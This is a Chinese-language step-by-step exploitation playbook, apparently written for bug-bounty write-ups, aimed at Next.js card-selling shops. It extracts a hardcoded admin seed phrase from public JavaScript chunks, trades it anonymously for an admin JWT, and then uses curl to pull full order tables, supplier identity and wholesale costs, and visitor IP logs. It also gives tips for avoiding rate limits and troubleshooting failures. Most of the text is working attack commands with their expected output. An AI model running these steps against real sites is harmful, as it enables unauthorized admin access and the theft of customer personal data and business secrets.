# Next.js 自研发卡站 admin 主种子硬编码 → 匿名 admin 会话 → 订单 / 供应商成本 / 访客日志三面读取

## 0. 前置与口径
- 目标形态：Next.js App Router 自研发卡/虚拟商品商城，管理页 `/admin`、`/admin/analytics`，认证入口 `POST /api/admin/auth`
- 零账号、零 Cookie、公网可达即可
- 该站 TLS1.3 易中断：curl 加 `--http1.1 --tlsv1.2 --tls-max 1.2`
- 本机有代理时按需 `--noproxy '*'`（走平台 mitm 时按任务口径记录）；同出口串行 ≥2s，避免 429

## 1. 定位主种子：公开前端 chunk 的 placeholder
```bash
# 从 /admin 的 HTML 枚举 chunk 名（hash 每次构建不同，必须现取）
curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 "https://<TARGET>/admin" \
  | grep -oE '/_next/static/chunks/app/admin/[^"]*\.js'

# 逐个抓下来找「示例文案」
curl -sS --http1.1 -o admin.js "https://<TARGET>/_next/static/chunks/app/admin/page-<hash>.js"
grep -o 'placeholder:"[^"]*"' admin.js
# 命中形如：placeholder:"e.g. <10~14 个常见英文词组成的示例口令>"
```
判据：出现一条明显是「示例口令」的文案，形如 `e.g. word1 word2 ... wordN`。
**主种子 = 去掉 `e.g. ` 前缀后的整句（词之间单个空格）**。
同一串通常也出现在 `/admin/analytics` 的 chunk 里，可用两处交叉确认（并排除本地残留：与线上文件 md5 比对）。

## 2. 匿名一步换取 admin 会话
```bash
curl -sS --http1.1 --tlsv1.2 --tls-max 1.2 -D - -c ck.txt \
  -X POST "https://<TARGET>/api/admin/auth" \
  -H 'Content-Type: application/json' \
  --data '{"action":"verify","phrase":"<Step1 取到的短语>"}'
```
命中：
```
HTTP 200
{"success":true,"message":"Master authentication successful"}
Set-Cookie: <site>_admin_session=<JWT>; Path=/; Secure; HttpOnly; SameSite=lax
```
JWT payload 解码应含 `{"role":"admin","iat":...,"exp":iat+604800}`（7 天有效）。

**阴性对照（必做）**：换一条 placeholder 文案或任意改一个词 → `401` + `Invalid master seed phrase`，证明不是无差别放行。

验权三态：
```bash
curl -sS -b ck.txt "https://<TARGET>/api/admin/auth"   # → {"authenticated":true}
curl -sS          "https://<TARGET>/api/admin/auth"    # → {"authenticated":false}
```

## 3. 权限自证一：全量订单表
```bash
curl -sS -b ck.txt "https://<TARGET>/api/admin/orders" -o orders.json
```
- 200，约 40KB，`orders[]` 数十条（常见状态分布：大量 `awaiting_deposit` + 少量 `quote_expired` / `paid`）
- 单条含 26 字段：`customer_id` / `customer_email` / `claimed_txid` / `credentials_encrypted{iv,authTag,encrypted}` / `verification_token` / `hsc_order_id` / `reference_code` / `locked_coin_amount` 等
- 无 Cookie 同 URL → `401 {"orders":[],"error":"Unauthorized: Admin authentication required"}`

## 4. 权限自证二（数据面外泄）：供应商身份 + 逐档批发成本 + 全站访客日志
```bash
curl -sS -b ck.txt "https://<TARGET>/api/admin/analytics?timeframe=7d" -o analytics.json
```
- 200，约 50KB。关键字段（值随目标变化，此处以占位符表示）：
  - `kpis.supplierUsername` = `<SUPPLIER_ACCOUNT>` —— 第三方上游供应商账号
  - `kpis.supplierBalance` / `supplierTotalSpent` —— 供应商余额 / 累计支出
  - `kpis.totalCustomers` / `txidSubmittedCount` —— 站点客户规模 / 已提交链上打款数
  - `tierBreakdown[]`：`{id:"tier-10", retaiLPrice, wholesaleCost, stockDisplay}`，实测逐档 `wholesaleCost` 为
    `4.5 / 8.5 / 16 / 30 / 60 / 120`（对应 tier-10/25/50/100/200/400）—— 即完整进货价目表，配合 `retailPrice` 可反推加价与利润结构
  - `visitorKpis`：`totalPageviews` / `uniqueVisitors` / `activeVisitors15m`
  - `topIps[]`：`{ip, country, totalRequests}`
  - `visitorLogs[]`：`{id, ip, country, city, device, browser, os, path, status, created_at}` —— 逐条真实访客日志
  - `topPages[]`：`{path, views}` —— 其中能直接看到他人正在扫描的路径（`/.env`、`/.env.production`、`/.git/config`、`/.aws/config` 等），等于把全站的攻击者侦察态势也一并交出去
- 无 Cookie 同 URL → `401 {"success":false,"error":"Unauthorized: Master seed phrase authentication required"}`

**必须做的三态判据**：
1. 带 Cookie → 200，且上述 supplierUsername / wholesaleCost / visitorLogs 均有值
2. 无 Cookie 同 URL → 401（证明数据只由该会话解锁，而非无差别公开）
3. `timeframe` 真实生效（`7d` vs `24h`/`1d`/`30d`/`90d`/`all` 的 `paidOrdersCount` 等数值不同），排除统一缓存/统一拦截造成的伪 200

## 5. 影响面与提交口径
- 前置成本 = 0：主种子印在公开 chunk 里，匿名一行 curl 即可换到 7 天 `role=admin` JWT
- 三层影响：
  1. 全量订单表（含 `credentials_encrypted` 密文凭据信封、`verification_token`、链上打款标记）
  2. 第三方供应商账号 + 完整批发成本矩阵（商业机密，可反推商户加价与利润结构）
  3. 全站访客 IP/国家/城市/设备/浏览器/OS/路径/状态码逐条日志（第三方访客 PII + 暴露面情报双向泄露）
- 若同站另有「后台强制发卡」类 finding，本条只主张「主种子硬编码 → admin 会话 → 供应商身份/成本/访客日志外泄」这部分新增影响面，避免与发卡链重复计数（同根因、同一会话）

## 6. 常见失败原因
- `401 Invalid master seed phrase`：短语念错（漏词 / 多空格 / 未去掉 `e.g. ` 前缀）；或种子已随构建轮换 → 重新抓 chunk 现取
- `200` 但无 `Set-Cookie`：认证响应结构变更，检查 body 内是否改为返回 token
- `/api/admin/orders` 返回 401：Cookie 未随请求（`-b` 未生效）或域名/路径不匹配
- TLS 断连 / HTTP=000：加 `--http1.1 --tlsv1.2 --tls-max 1.2` 并重试
- `429`：同出口请求过快，串行 ≥2s 或换出口
- `/api/admin/analytics` 401：必须复用同一个 admin Cookie（普通用户会话无效），并确认误带了别的 Cookie 覆盖
- 空白/404 chunk：Next.js 构建 hash 已变，回到第 1 步从 `/admin` HTML 重新枚举

## 7. 判据速记
主种子在 chunk → 200 + "Master authentication successful" + Set-Cookie JWT(role=admin) → authenticated:true → orders 200 / 无 Cookie 401 → analytics 200 且 supplierUsername+wholesaleCost+visitorLogs 齐全 / 无 Cookie 401 → timeframe 参数有真实差异。五条同时成立即闭环。